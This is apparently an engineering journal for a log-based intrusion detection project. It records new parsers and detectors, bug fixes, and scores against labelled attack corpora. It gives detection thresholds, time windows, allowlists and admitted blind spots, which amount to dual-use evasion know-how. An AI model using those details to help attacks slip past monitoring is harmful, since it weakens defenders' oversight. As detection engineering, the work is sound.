  suite against 40 from the pipeline, with nothing failing.** A test that reads
  its input differently from the pipeline stops testing the pipeline, which is
  the lesson Day 4 already recorded about the detector list; it simply had not
  been applied to sources. Now imported, not restated.
- **Where a source reports failure itself, density must not run at all.**
  systemd states failure directly (`Failed with result`) and counts restarts
  (`restart counter is at N`), so `SELF_REPORTING = {"syslog"}` switches the
  density path off for that source. Docker and ssh keep it, because
  `container_died` fires on every normal exit and nothing better is available
  there. This is the envelope/message principle applied to detection: use what
  the author of the log actually tells you, rather than inferring it.
- **A restart counter of 1 is not a finding.** `restart counter is at 1` is
  systemd restarting something once, which is it working as intended — snapd
  does it routinely. Only `>= 2` says the restart did not help. A declared
  failure, by contrast, is a finding on its own.

### Bugs fixed

- **The density bands were producing false positives and missing every real
  failure, and the new fixture proved it on arrival.** Wiring the syslog
  fixture in raised `service_instability` on `User Manager for UID 0` and
  `User Runtime Directory /run/user/0` — both `user@0.service`, which systemd
  starts and stops on **every root login** — while the three units in the same
  fixture that had genuinely failed (`lscpd.service`, `deka-agent.service`,
  `deka-monitoring-agent.service`, each with `Failed with result`) raised
  nothing at all. That is exactly the 9-alerts-4-high-0-real-failures result
  measured on the full corpus on Day 16, reproduced in 80 fixture lines.
  After the fix: the three real failures fire, `snapd.service` (a scheduled
  restart with no failure) stays silent, and both false positives are gone.

### Lessons

**A fixture earns its keep the moment it lands.** The syslog fixture was added
for coverage and immediately falsified a detector — which is more than the
synthetic SSH fixture has ever been able to do, because that one was written
alongside its own parser and agrees with it by construction. Eight of the nine
fixtures are now real captures.

**Two pinned sets were regenerated rather than hand-edited**, and that is worth
recording honestly: `EXPECTED_EVENT_TYPES` (82 types) and `EXPECTED_ALERTS`
(40 rows) were produced by running the pipeline and checking the output against
the fixture, not derived independently. They pin against future *change*; they
do not independently verify present correctness. The real verification remains
`evaluate.py` against the labelled corpora.


---

## Day 18

**Dates:** 2026-12-10
**Commits:** `0043601`, `86c0296`, `82eac83`, plus this entry

### Summary

Three detection gaps closed on AIT v2.1, chosen by asking the harness where
recall was actually lost rather than by guessing. **Step recall 0.571 → 0.810,
with alert precision at 1.000 the whole way.**

| | before | after |
|---|---|---|
| AIT v2.1 step recall | 0.571 (12/21) | **0.810 (17/21)** |
| AIT v2.1 alert precision | 1.000 | **1.000** |
| AIT v1.1 | 1.000 / 0.678 | unchanged |
| org-x | 0.800 / 0.900 | unchanged |

Five steps closed: `attacker_vpn`, `network_scan`, `service_scan`,
`traceroute`, `attacker_change_user`. Ten parsers, fourteen detectors.

### Implemented features

- **OpenVPN parser + `vpn_new_location`.** The attack session is byte-for-byte
  indistinguishable from a legitimate login — certificate verifies, key usage
  checks out, virtual IP granted. What separates it is the account's own
  history: `bpotter` used one address on five days and a different one once,
  and every other account in the log is single-homed. 1 alert, 0 false
  positives.
- **`dns_reverse_sweep`.** Keyed on the client address, not the parent zone.
- **`service_account_auth`.** A service identity authenticating *as another
  account* — `www-data` running `su`. The same thesis the rest of
  `post_exploitation` already rests on: the account is the signal.
- **`check_scores.py`.** Floors for each corpus score, re-running the real
  harness, skipping any corpus whose data is absent.

### Architecture decisions

- **When a rule is declined, record the signal it tried, not just the verdict.**
  Reverse sweeps had been declined earlier, correctly, for the signal then
  tested: `dns_subdomain_scan` keys on children of one parent, and a /24 sweep
  spreads across one `in-addr.arpa` parent per /24, so fan-out peaks at 4 where
  benign reaches 3. Because that reasoning was written down rather than just
  the "no", it was possible to see that the fix was **a different key, not a
  different threshold**. The docstring now says so explicitly so nobody retries
  the per-parent form.
- **Floors, never exact values, and outside the test suite.** Detection work is
  supposed to move these numbers up; a test that fails on an improvement gets
  deleted within a week. And the corpora are gitignored and take minutes, so a
  suite that needs them is a suite people stop running. `check_scores.py` is
  separate, skips absent data, and its floors are the reviewable record of what
  was measured even for someone holding none of the data.
- **org-y is excluded from the scored results, and that is a judgement about
  the metric rather than about the data.** Six of its ten "attack steps" are
  one or two labelled lines each — three of them the same action suffixed
  `_1`/`_2` — while a seventh is 777,978 lines. A step recall over that mostly
  measures how many single-line steps are invisible. Its labels also share
  org-x's defects, org-x already represents that family, and scoring it needs
  ~13 GB on a 15 GB machine. Everything org-y actually contributed came from
  reading its component logs directly: the `service_anomaly` band evidence and
  the live cron malware.

### Bugs fixed

- **Every failed PAM authentication was being typed as a success.** auditd wraps
  the PAM payload in `msg='...'`, so `res` is the last field inside it and
  `KEY_VALUE`'s `\S*` swallowed the closing single quote — `res=failed'` never
  equalled `"failed"`. Fixed at the root in `strip()`, which now removes `'` as
  well as `"` and therefore covers whichever field lands last on a record type
  nobody has read yet. Blast radius measured across all five audit corpora:
  `res` is the only field any value of which changes, 2 records reclassify
  corpus-wide, both `uid=0`, zero alerts added.

  It had never surfaced because **nothing consumed `audit_auth_*`** — the event
  types were emitted and read by nobody. The bug was found by building the
  first consumer of its own data, which is an argument for writing the detector
  that reads a parser's output rather than leaving the output unread.
- Two fields were parsed and thrown away: `acct` was captured and never
  promoted, so a detector could not name who was authenticated *as* — the whole
  finding. And `res`/`terminal` were read only inside the `USER_AUTH` branch,
  leaving `CRED_ACQ` with no outcome even though the record states one.

### Lessons

**My own measurements were the weak link twice in one session, and both times
an agent caught it.** For the sweep rule I supplied "benign max 4 distinct PTR
names" — un-windowed, and it classified `172.17.131.81` as a scanner because it
carried labelled lines. Windowed, that client reaches 6: 1,788 lookups of only
11 names, which is monitoring-shaped repetition and exactly the risk named in
the brief, sitting inside the corpus rather than hypothetical. The threshold
went to 12 on the corrected ceiling. The same agent found the window was
load-bearing in a way I had not considered — at 300s the rule misses
`service_scan`, which runs 13 minutes after the network scan ends.

**The number that makes a rule shippable is the benign one, and it has to be
measured first.** For `service_account_auth` the obvious failure mode was
service-account PAM authentication being routine. Measured before anything was
built: **1,112 PAM events across 1,098,582 lines on four hosts, three of them
running webmail, and not one has a non-root actor.** That is structural rather
than lucky — authenticating anybody means reading the password store, so the
helper is root or setuid-root. It is also why the rule needs no mirror of
`EXPECTED_SHADOW_READERS`.

**Recall that cannot be earned should be named, not chased.**
`172.17.131.81`'s 22 `service_scan`-labelled lines are one name repeated 22
times, unreachable by any distinct-name rule. The three sweep steps land as
**one correlated finding**, not three independent detections —
`service_scan`'s own burst is 6 distinct names in a second, at the benign
ceiling and undetectable alone.

**The generalization gap closed, which retires the project's old headline.**
Precision used to read 1.000 / 0.800 / 0.500 across the three corpora and that
descending spread was the finding. It now reads 1.000 / 1.000 / 0.800. The
README no longer claims a gap it does not have; the Day 12 entry that reported
it is annotated rather than rewritten, because a journal that edits its history
to match today's code stops being evidence.


---

## Day 19

**2026-12-11 — shipping it: the dashboard, the README, and the collector that was never needed here**

Nothing in the detection engine changed today. The work was making what exists
legible to somebody who has not read the code, and finally building the piece
that was deferred on Day 1 and stayed deferred for a reason worth writing down.

### The collector, and why it was never wired in

Automated log collection sat at the top of the roadmap for eighteen days and
was never built. The honest reason is not that it was hard:

**Three machines could not produce anything close to a public corpus.** A
laptop, an always-on homelab and a deliberately vulnerable Metasploitable VM,
combined, never came near what AIT and the org datasets gave. A quiet home
network generates very little — a handful of SSH logins, cron on schedule, a
web server nobody is attacking. The lines that matter are the ones an attacker
writes, and nobody was attacking. One AIT host alone carried 12.4 GB of auditd
across 59.5 million lines.

Two consequences, both of which outlived the decision:

- **Local logs cannot measure detection quality**, because precision and
  recall need labels and nobody labelled them. Every number in this project
  comes from labelled data for exactly that reason.
- **`main.py` has to stay reproducible.** The suite pins 442 events and 41
  alerts; a pipeline reading whatever today's machine logged could not be
  pinned to anything.

So it shipped today as a deliberate step rather than as part of the pipeline.
`deploy/collect.py` surveys all ten sources, reports what it *cannot* read
rather than failing — on most hosts a normal user can read some and not others
— and copies the readable ones. `deploy/install.sh` sets up the three sources
that log nothing until configured: auditd rules, a systemd unit capturing
`docker events` to a file, and dnsmasq `log-queries`.

Three details that are not incidental:

- **The auditd rules mirror `audit_parser.py` exactly.** Nothing is logged that
  no detector reads. Volume is auditd's whole problem, and a rule file written
  by enthusiasm rather than by the parser is how a host ends up with 59.5M
  lines nobody reads.
- **Docker needed a unit, not a path.** `docker events` is an in-memory stream
  lost on daemon restart — there is no file to collect until something writes
  one continuously. That is why the Day 1 "Docker events collector" was never
  a copy job.
- **`install.sh` is a dry run unless given `--apply`.** It edits `/etc` and
  restarts daemons.

Run on the laptop, `collect.py` finds **4 of 10 sources readable and 6
absent**, which is the same finding as the section above in miniature, and is
the most concise evidence for it in the repository.

### Dashboard

Rebuilt. Every chart is SVG written by `dashboard.py` itself, for the same
reason the engine has no `requirements.txt`. The page gained score dials, a
light/dark theme that follows the system and can be toggled, per-source
colours reused across every chart, and — the part that matters — a **funnel
per corpus showing labelled → parsed → cited**, so the metric split the whole
evaluation rests on is visible rather than described. Screenshots captured
headless into `screenshots/`.

### A miscount, corrected

Day 18's entry and the README both said **fifteen detectors**. The registry
holds **fourteen**. Corrected in three places. The count now comes from
`len(DETECTORS)` on the dashboard rather than from a word typed into a
template, which is the same reason the test imports `sources()` from
`main.py`: a number stated in two places is a number that will disagree with
itself.

### README

Rewritten around the measured result rather than around the roadmap. The
status section, the phase list and every 🚧 are gone — not because the work
stopped, but because the project reached what it was aimed at, and a README
that still reads as a plan misrepresents a finished thing. What replaces them
is a **Potential upgrades** section: historical retention, streaming over
batch, a detector that reads `ids_alert`, multi-host correlation,
resource-anomaly detection, and trust tiers derived from the live interface
list. Each is a next step with a reason, not a gap.

---

## Current Status

**Estimated project completion:** ~90% (weighted across all 11 phases)

**Current phase:** Phases 0, 1, 4 and 7 complete; Phase 2 (Parsers) 95% — the collector ships in `deploy/`, deliberately outside the reproducible run; Phase 3 (Detection) 90%; Phase 5 (Outputs) 60%; Phase 11 (Evaluation) 90%

**Current focus:**
> **Ten parsers, fourteen detectors**, scored against three public labelled corpora, two of which were scored blind on first contact — and then used to close the gaps that first contact exposed.
>
> | Corpus | Alert precision | Step recall |
> |---|---|---|
> | AIT v1.1 (developed against) | **1.000** | 0.678 — the corpus ceiling |
> | AIT v2.1 (blind at first contact) | **1.000** | 0.810 |
> | org-x (blind at first contact) | **0.800** | 0.900, honestly 0.800 |
>
> Floors are pinned in `check_scores.py`, which re-runs the harness and fails if a score drops. That exists because suppression logic twice silently moved the headline number and both times it was found by hand rather than by a test. (The per-type cap lasted four days, 2026-10-31 to 2026-11-04 — the point is not how long it sat there, but that nothing failed while it did.)
>
> The old headline — precision descending 1.000 / 0.800 / 0.500 across corpora — has been **closed** by the work that measurement identified. What remains is near-uniform precision with the honest caveats moved into the recall column.

**Shipped and closed:**
- **Collection (`deploy/`).** A survey-first collector for all ten sources and an installer for the three that log nothing until configured. Never wired into `main.py` on purpose: the fixture run stays reproducible, and local logs have no labels so they cannot measure anything. The reason it was deferred for eighteen days is recorded in Day 19 — three machines could not approach a public corpus in volume or variety, no matter what was tried.
- **Dashboard (Phase 7).** SVG charts written by `dashboard.py`, light/dark, and a labelled → parsed → cited funnel per corpus.

**Next milestone:**
- **Verify the three detectors that have never executed on real data.** Trust tiers, the `su` correlation and `persistence` are covered only by synthetic asserts — the fixture has no successful root login, one `su` line and zero `su` failures. Verifying trust tiers is specific and cheap: `python3 main.py --live` **on the homelab**, which has real tailnet root logins. The Kali laptop cannot do it.
- **Decide item 213** — whether `credential_spray` should see mail events. One line; it converts AIT v1.1's `vrfy` from never-detected to detected, and is measured safe (no 300s window among the Dovecot failures holds 8 distinct users). It stretches a privilege-escalation detector to cover mail, so it is a judgement call, not a task.
- **A detector that reads `ids_alert`.** The Suricata parser produces events nothing consumes — coverage without detection.
- **Retune the docker side of `service_anomaly`.** The systemd side now uses systemd's own failure signal; the docker bands remain untuned for short-lived containers, where `container_died` fires on every normal exit.
- **Historical retention (Phase 5)** — still the dependency under the live dashboard, the AI layer and lateral movement, and the same batch-only wall Phase 9 hits.

**Closed, not deferred:**
- The DNS coverage gap, the reverse-sweep detection gap, and the service-account authentication gap. AIT v2.1 went 0.381 → 0.810 across Days 16–18.
- The generalization gap in alert precision.
- `KNOWN_ROOT_IPS`, replaced by trust tiers.
- The read-versus-write blind spot on credential and cron files.
- The `Feb 29` parse abort; the silently-dropped hex EXECVE argument; and every failed PAM authentication reading as a success.
- The gap between `main.py` and `evaluate.py` — all ten parsers are in the reproducible run, and the test imports the source list rather than restating it.
- **org-y, excluded by decision rather than left open.** Its step metric is not meaningful (6 of 10 steps are 1–2 lines), its labels share org-x's defects, and scoring it needs ~13 GB. Its real contributions came from targeted reads of its component logs, which are already in hand.

**Known limitations, recorded rather than fixed:**
- Days 7–14 of this journal were reconstructed in one sitting on 2026-11-18, not written contemporaneously.
- Three detectors are unverified against real data (above).
- Several allowlists are *reasoned* rather than *measured* and say so in their files: `post_exploitation.BENIGN_SERVICE_PROGRAMS` has a measured core and a reasoned tail; `persistence.EXPECTED_READERS` is reasoned throughout.
- `service_account_auth` keys on the actor, not the program. A host whose web application authenticates its own users through PAM would fire on every login. No AIT host does it, so there is nothing measured to exclude.
- `dns_reverse_sweep` will name any flow collector or FCrDNS mail server on day one and needs an allowlist of collector addresses before it points at such a network.
- The parser is blind to kernel-level compromise: across 156,714 lines of two real corpora there were zero OOM kills, zero segfaults and zero netfilter drops, so those rows would be guesses at the spelling of the most important line in the file.

---

*Journal maintained day-by-day. Each working session appends a new Day section reconstructed from real commit history.*
